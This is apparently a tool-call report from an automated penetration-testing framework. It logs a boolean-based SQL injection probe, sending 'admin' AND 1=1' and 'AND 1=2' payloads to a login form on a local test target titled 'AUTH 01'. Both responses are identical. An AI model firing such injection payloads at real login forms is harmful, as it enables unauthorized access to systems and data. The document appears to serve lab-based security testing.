# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-5
- **Identifier**: bool_sqli_true_false_compare
- **Call ID**: 3Iwt05D8M7URTyo1lfhwpVy3Snr

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 2
delay-seconds: 0
https: auto
max-body-size: 512
method: GET
packet: |-
    POST /index.php HTTP/1.1
    Host: 127.0.0.1:32827
    Content-Type: application/x-www-form-urlencoded
    User-Agent: Mozilla/5.0

    {{PATH}}
paths: |-
    username=admin%27+AND+1%3D1+--%2B&password=anything&isAdmin=false
    username=admin%27+AND+1%3D2+--%2B&password=anything&isAdmin=false
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 2
[info] Concurrency: 2, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/2] username=admin%27+AND+1%3D1+--%2B&password=anything&isAdmin=false -> Status: 200, Size: 3223 bytes
[info] [2/2] username=admin%27+AND+1%3D2+--%2B&password=anything&isAdmin=false -> Status: 200, Size: 3223 bytes
[info] === Batch Request Summary ===
[info] Total: 2, Success: 2, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1470233762.txt
[info] === Batch HTTP Request Results ===
Total Requests: 2
Successful: 2
Filtered: 0
Errors: 0

--- Request #1 ---
Path: username=admin%27+AND+1%3D1+--%2B&password=anything&isAdmin=false
Status: 200
Size: 3223 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 09:33:52 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3223

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 01</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image:
... (truncated)

--- Request #2 ---
Path: username=admin%27+AND+1%3D2+--%2B&password=anything&isAdmin=false
Status: 200
Size: 3223 bytes
HTTPS: false
Response (truncated to 512 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 09:33:52 GMT
Server: Apache/2.4.25 (Debian)
X-Powered-By: PHP/5.6.40
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 3223

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AUTH 01</title>
    <style>
        body {
            background-color: #FFD90F; /* Bright yellow, reminiscent of The Simpsons */
            background-image:
... (truncated)


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      username=admin%27+AND+1%3D1+--%2B&password=an...   200      3223      
[info] 2      username=admin%27+AND+1%3D2+--%2B&password=an...   200      3223      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
